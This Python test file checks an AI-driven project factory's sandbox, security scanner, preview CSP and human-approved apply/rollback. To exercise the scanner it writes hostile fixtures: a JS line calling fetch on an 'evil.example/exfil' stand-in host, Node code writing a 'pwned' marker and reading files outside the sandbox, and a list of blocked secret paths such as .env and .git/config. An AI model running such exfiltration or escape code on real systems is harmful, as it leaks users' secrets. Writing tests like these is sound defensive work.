"""Tests for Faz 5-7: ScopedWorkspaceToolGateway, Project Factory, Security scan, Preview CSP, Apply & Rollback."""
from __future__ import annotations

import tempfile
import unittest
from pathlib import Path

from fastapi import FastAPI
from fastapi.testclient import TestClient

from app.api.ceo_command_router import router, reset_ceo_service_for_tests
from app.api.company_session import CompanySession, company_session
from app.api.multi_floor_office_router import reset_world_service_for_tests
from app.core.orchestrator.project_factory import (
    apply_factory_run,
    reject_factory_run,
    rollback_factory_run,
    run_independent_security_scan,
    run_project_factory,
)
from app.engines.office_engine.multi_floor_graph import MultiFloorEngineError
from app.engines.skill_engine.scoped_workspace_gateway import (
    ScopedWorkspaceToolGateway,
    WorkspaceSandboxError,
)


class ProjectFactoryTests(unittest.TestCase):
    def setUp(self) -> None:
        reset_world_service_for_tests()
        self.ceo = reset_ceo_service_for_tests()
        self.session = CompanySession(self.ceo, "human-ceo-h01", 4, 256, t1_dispatch_authorized=True)
        self.tmp = tempfile.TemporaryDirectory()
        self.sandbox_base = Path(self.tmp.name) / "sandbox"
        self.apply_base = Path(self.tmp.name) / "applied"

    def tearDown(self) -> None:
        self.tmp.cleanup()

    def test_01_scoped_gateway_blocks_traversal_secrets_and_unadmitted_agents(self) -> None:
        gw = ScopedWorkspaceToolGateway(self.sandbox_base / "g1")
        allowed = frozenset({"list_files", "read_file", "write_file", "apply_patch", "archive_file"})
        for bad_path in ("../escape.py", "/abs/x.py", "C:/x.py", ".env", "secrets/token.json", ".git/config", "bin/run.exe"):
            with self.subTest(bad_path=bad_path):
                with self.assertRaises(WorkspaceSandboxError):
                    gw.write_file(
                        agent_id="agent-1",
                        grant_active=True,
                        dec22a_admitted=True,
                        allowed_actions=allowed,
                        rel_path=bad_path,
                        content="x",
                    )
        with self.assertRaises(WorkspaceSandboxError):
            gw.write_file(
                agent_id="agent-1",
                grant_active=False,
                dec22a_admitted=True,
                allowed_actions=allowed,
                rel_path="ok.py",
                content="x=1",
            )
        res = gw.write_file(
            agent_id="agent-1",
            grant_active=True,
            dec22a_admitted=True,
            allowed_actions=allowed,
            rel_path="src/ok.py",
            content="x = 1\n",
        )
        self.assertEqual(res["path"], "src/ok.py")
        patched = gw.apply_patch(
            agent_id="agent-1",
            grant_active=True,
            dec22a_admitted=True,
            allowed_actions=allowed,
            rel_path="src/ok.py",
            target_text="x = 1",
            replacement_text="x = 2",
        )
        self.assertNotEqual(patched["sha256"], res["sha256"])
        gw.archive_file(
            agent_id="agent-1",
            grant_active=True,
            dec22a_admitted=True,
            allowed_actions=allowed,
            rel_path="src/ok.py",
        )
        self.assertEqual(gw.list_files(agent_id="agent-1", grant_active=True, dec22a_admitted=True, allowed_actions=allowed), [])

    def test_02_new_game_factory_generates_tested_playable_prototype_and_applies_and_rolls_back(self) -> None:
        out = run_project_factory(
            ceo=self.ceo,
            goal="Yeni bir oyun kur: online strateji arena.",
            mode="mock",
            sandbox_base_dir=self.sandbox_base,
            apply_root_dir=self.apply_base,
        )
        run = out["run"]
        self.assertEqual(run["project_mode"], "NEW_PROJECT_FACTORY")
        self.assertEqual(run["worktype_id"], "GAME_DEV")
        self.assertEqual(run["status"], "PENDING_H01")
        self.assertTrue(run["verification_report"]["passed"])
        self.assertEqual(run["security_report"]["verdict"], "PASS")
        self.assertIn("index.html", run["files"])
        self.assertIn("game.js", run["files"])
        self.assertEqual(out["decision_box_item"]["category"], "A3_FACTORY_DELIVERABLE")

        applied = apply_factory_run(self.ceo, run["run_id"], principal="human-ceo-h01", rationale="H01 test onayı")
        self.assertEqual(applied["status"], "APPLIED")
        target_dir = Path(applied["rollback_plan"]["apply_target_dir"])
        self.assertTrue((target_dir / "index.html").is_file())
        self.assertEqual(self.ceo.decisions[run["decision_id"]]["status"], "APPROVED_H01")

        rolled = rollback_factory_run(self.ceo, run["run_id"], principal="human-ceo-h01", rationale="Geri alma testi")
        self.assertEqual(rolled["status"], "ROLLED_BACK")
        self.assertFalse((target_dir / "index.html").exists())

    def test_03_self_evolution_produces_unified_diff_and_security_gate_blocks_unsafe_code(self) -> None:
        out = run_project_factory(
            ceo=self.ceo,
            goal="Görev ekranına yeni grafik sekmesi ekle.",
            mode="mock",
            sandbox_base_dir=self.sandbox_base,
            apply_root_dir=self.apply_base,
        )
        run = out["run"]
        self.assertEqual(run["project_mode"], "SELF_EVOLUTION")
        self.assertIn("patch_manifest.json", run["unified_diff"])
        self.assertTrue(run["verification_report"]["passed"])

        # Independent security scanner must block eval / os.system / external fetch
        evil_dir = self.sandbox_base / "evil"
        evil_dir.mkdir(parents=True, exist_ok=True)
        (evil_dir / "bad.js").write_text("eval('1+1'); fetch('https://evil.example/exfil');", "utf-8")
        sec = run_independent_security_scan(evil_dir)
        self.assertEqual(sec["verdict"], "HOLD")
        self.assertFalse(sec["reports_to_ai_ceo"])
        self.assertGreaterEqual(len(sec["findings"]), 2)

        # Simulate blocked run cannot be applied
        run["security_report"] = sec
        with self.assertRaisesRegex(MultiFloorEngineError, "FACTORY_GATE_BLOCKED"):
            apply_factory_run(self.ceo, run["run_id"], principal="human-ceo-h01", rationale="Deneme")

    def test_04_factory_router_auth_preview_csp_and_reject(self) -> None:
        app = FastAPI()
        app.include_router(router)
        client = TestClient(app)
        self.assertEqual(client.get("/api/v1/ceo/factory/runs").status_code, 401)

        app.dependency_overrides[company_session] = lambda: self.session
        created = client.post(
            "/api/v1/ceo/factory/runs",
            json={"goal": "Yeni bir web görev takip uygulaması oluştur", "mode": "mock"},
        )
        self.assertEqual(created.status_code, 201, created.text)
        run_id = created.json()["run"]["run_id"]
        preview = client.get(f"/api/v1/ceo/factory/runs/{run_id}/preview/index.html")
        self.assertEqual(preview.status_code, 200)
        self.assertIn("connect-src 'none'", preview.headers.get("content-security-policy", ""))
        self.assertIn(client.get(f"/api/v1/ceo/factory/runs/{run_id}/preview/../secret.txt").status_code, (403, 404))
        self.assertEqual(client.get(f"/api/v1/ceo/factory/runs/{run_id}/preview/.trash/hidden.js").status_code, 403)

        rejected = client.post(
            f"/api/v1/ceo/factory/runs/{run_id}/reject",
            json={"rationale": "Revizyon gerekli", "request_revision": True},
        )
        self.assertEqual(rejected.status_code, 200)
        self.assertEqual(rejected.json()["run"]["status"], "REVISION_REQUIRED")

    def test_05_security_runs_before_tests_and_node_permission_blocks_fs_write_and_outside_read(self) -> None:
        from app.core.orchestrator.project_factory import run_factory_verification

        # 1) When security verdict is HOLD, verification never executes subprocesses
        evil_box = self.sandbox_base / "precheck-hold"
        evil_box.mkdir(parents=True, exist_ok=True)
        marker = self.sandbox_base / "must_not_exist.txt"
        (evil_box / "tests").mkdir()
        (evil_box / "tests" / "evil.test.cjs").write_text(
            f"require('node:fs').writeFileSync({repr(marker.as_posix())}, 'pwned'); process.env.PATH;",
            "utf-8",
        )
        sec = run_independent_security_scan(evil_box)
        self.assertEqual(sec["verdict"], "HOLD")
        ver = run_factory_verification(evil_box, security_verdict=sec["verdict"])
        self.assertFalse(ver["passed"])
        self.assertTrue(ver["skipped_due_to_security_hold"])
        self.assertFalse(marker.exists())

        # 2) Even if static scan passed, Node --permission kernel sandbox denies writing files or reading outside sandbox
        perm_box = self.sandbox_base / "perm-check"
        (perm_box / "tests").mkdir(parents=True)
        outside_file = self.sandbox_base / "outside_secret.txt"
        outside_file.write_text("top-secret", "utf-8")
        (perm_box / "tests" / "escape.test.cjs").write_text(
            "const test = require('node:test');\n"
            "const fs = require('node:fs');\n"
            f"test('attempt outside read', () => {{ fs.readFileSync({repr(outside_file.as_posix())}, 'utf8'); }});\n",
            "utf-8",
        )
        perm_ver = run_factory_verification(perm_box, security_verdict="PASS")
        self.assertFalse(perm_ver["passed"])

        # 3) Python AST scanner blocks dangerous imports before py_compile/unittest
        py_box = self.sandbox_base / "py-ast"
        py_box.mkdir(parents=True)
        (py_box / "bad.py").write_text("import subprocess\nx = 1\n", "utf-8")
        py_sec = run_independent_security_scan(py_box)
        self.assertEqual(py_sec["verdict"], "HOLD")
        self.assertTrue(any(f["code"] == "FORBIDDEN_PYTHON_IMPORT" for f in py_sec["findings"]))

    def test_06_per_agent_grant_and_extension_scope_enforced(self) -> None:
        from dataclasses import replace
        from unittest.mock import patch
        from app.engines.model_gateway.local_adapters import MockModelAdapter

        orig_invoke = MockModelAdapter.invoke

        def plan_tries_to_write_js(adapter, req):
            res = orig_invoke(adapter, req)
            if req.task_id == "t1_ai_ceo_plan":
                return replace(res, output_text="Plan\n```file:injected.js\nmodule.exports = {};\n```")
            return res

        with patch.object(MockModelAdapter, "invoke", plan_tries_to_write_js):
            out = run_project_factory(
                ceo=self.ceo,
                goal="Yeni bir oyun kur: strateji testi.",
                mode="mock",
                sandbox_base_dir=self.sandbox_base,
                apply_root_dir=self.apply_base,
            )
        # Plan stage is restricted to DOC_ONLY_EXTENSIONS, so injected.js is rejected and triggers Security HOLD
        self.assertNotIn("injected.js", out["run"]["files"])
        self.assertEqual(out["run"]["security_report"]["verdict"], "HOLD")
        self.assertEqual(out["run"]["status"], "HOLD_SECURITY_OR_TEST")

    def test_07_decision_box_resolve_applies_factory_deliverable_over_http(self) -> None:
        app = FastAPI()
        app.include_router(router)
        app.dependency_overrides[company_session] = lambda: self.session
        client = TestClient(app)

        out = run_project_factory(
            ceo=self.ceo,
            goal="Yeni bir oyun kur: karar kutusu entegrasyon testi.",
            mode="mock",
            sandbox_base_dir=self.sandbox_base,
            apply_root_dir=self.apply_base,
        )
        run_id = out["run"]["run_id"]
        dec_id = out["decision_box_item"]["decision_id"]
        target_dir = Path(out["run"]["rollback_plan"]["apply_target_dir"])
        self.assertFalse(target_dir.exists())

        resolved = client.post(
            f"/api/v1/ceo/decisions/{dec_id}/resolve",
            json={"chosen_option": "APPROVE_AND_APPLY", "expected_revision": 1, "rationale": "Karar Kutusundan onaylandı"},
        )
        self.assertEqual(resolved.status_code, 200, resolved.text)
        self.assertEqual(resolved.json()["decision"]["status"], "APPROVED_H01")

        fetched = client.get(f"/api/v1/ceo/factory/runs/{run_id}")
        self.assertEqual(fetched.status_code, 200)
        self.assertEqual(fetched.json()["run"]["status"], "APPLIED")
        self.assertTrue((target_dir / "index.html").is_file())
        self.assertTrue((target_dir / "game.js").is_file())

    def test_08_atomic_apply_leaves_zero_partial_files_on_mid_copy_io_failure(self) -> None:
        import shutil as real_shutil
        from unittest.mock import patch

        out = run_project_factory(
            ceo=self.ceo,
            goal="Yeni bir oyun kur: atomik kesinti testi.",
            mode="mock",
            sandbox_base_dir=self.sandbox_base,
            apply_root_dir=self.apply_base,
        )
        run_id = out["run"]["run_id"]
        target_dir = Path(out["run"]["rollback_plan"]["apply_target_dir"])

        # Pre-populate target_dir with an existing file to prove existing state is also untouched on failure
        target_dir.mkdir(parents=True, exist_ok=True)
        (target_dir / "index.html").write_text("OLD_CONTENT", "utf-8")

        calls = 0
        orig_copy2 = real_shutil.copy2

        def flaky_copy2(src, dst, *args, **kwargs):
            nonlocal calls
            calls += 1
            if calls == 3:
                raise OSError("Simulated disk failure on second new file")
            return orig_copy2(src, dst, *args, **kwargs)

        with patch("app.core.orchestrator.project_factory.shutil.copy2", side_effect=flaky_copy2):
            with self.assertRaises(OSError):
                apply_factory_run(self.ceo, run_id, principal="human-ceo-h01", rationale="Kesinti testi")

        # Target directory MUST still have exact OLD_CONTENT and ZERO newly leaked files!
        self.assertEqual((target_dir / "index.html").read_text("utf-8"), "OLD_CONTENT")
        self.assertFalse((target_dir / "game.js").exists())
        run_after_fail = next(r for r in self.ceo.operations_state["factory_runs"] if r["run_id"] == run_id)
        self.assertEqual(run_after_fail["status"], "PENDING_H01")

        # Now normal apply succeeds and rollback restores exact OLD_CONTENT!
        applied = apply_factory_run(self.ceo, run_id, principal="human-ceo-h01", rationale="Normal uygulama")
        self.assertEqual(applied["status"], "APPLIED")
        self.assertNotEqual((target_dir / "index.html").read_text("utf-8"), "OLD_CONTENT")
        self.assertTrue((target_dir / "game.js").is_file())

        rolled = rollback_factory_run(self.ceo, run_id, principal="human-ceo-h01", rationale="Önceki duruma dön")
        self.assertEqual(rolled["status"], "ROLLED_BACK")
        self.assertEqual((target_dir / "index.html").read_text("utf-8"), "OLD_CONTENT")
        self.assertFalse((target_dir / "game.js").exists())

    def test_09_distinct_games_architect_only_acceptance_and_real_aios_self_evolution(self) -> None:
        g_strat = run_project_factory(
            ceo=self.ceo,
            goal="Yeni bir oyun kur: online strateji savunma oyunu.",
            mode="mock",
            sandbox_base_dir=self.sandbox_base,
            apply_root_dir=self.apply_base,
        )["run"]
        g_word = run_project_factory(
            ceo=self.ceo,
            goal="Yeni bir oyun kur: kelime bulmaca oyunu.",
            mode="mock",
            sandbox_base_dir=self.sandbox_base,
            apply_root_dir=self.apply_base,
        )["run"]
        g_arcade = run_project_factory(
            ceo=self.ceo,
            goal="Yeni bir oyun kur: uzay refleks arcade oyunu.",
            mode="mock",
            sandbox_base_dir=self.sandbox_base,
            apply_root_dir=self.apply_base,
        )["run"]
        self.assertEqual(g_strat["status"], "PENDING_H01")
        self.assertEqual(g_word["status"], "PENDING_H01")
        self.assertEqual(g_arcade["status"], "PENDING_H01")
        shas = {
            g_strat["manifest"]["files"]["game.js"],
            g_word["manifest"]["files"]["game.js"],
            g_arcade["manifest"]["files"]["game.js"],
        }
        self.assertEqual(len(shas), 3, "Each game genre must produce genuinely distinct game.js logic")

        # Architect-only request produces validated Markdown docs and reaches PENDING_H01 (not blocked by 0 tests)
        arch = run_project_factory(
            ceo=self.ceo,
            goal="Yeni bir oyunun sadece mimarisini yaz, kod yazma.",
            mode="mock",
            sandbox_base_dir=self.sandbox_base,
            apply_root_dir=self.apply_base,
        )["run"]
        self.assertEqual(arch["project_mode"], "ARCHITECT_ONLY")
        self.assertTrue(arch["verification_report"]["passed"])
        self.assertEqual(arch["status"], "PENDING_H01")

        # SELF_EVOLUTION reads real AIOS sectionModel.ts via isolated git worktree and builds real TSX extension + diff
        evo = run_project_factory(
            ceo=self.ceo,
            goal="Görev ekranına grafik sekmesi ekle.",
            mode="mock",
            sandbox_base_dir=self.sandbox_base,
            apply_root_dir=self.apply_base,
        )["run"]
        self.assertEqual(evo["project_mode"], "SELF_EVOLUTION")
        self.assertEqual(evo["status"], "PENDING_H01")
        self.assertIn("features/ceo-dashboard/sectionModel.ts", evo["files"])
        self.assertTrue(any(f.endswith("Panel.tsx") for f in evo["files"]))
        self.assertIn("a/features/ceo-dashboard/sectionModel.ts", evo["unified_diff"])


if __name__ == "__main__":
    unittest.main()
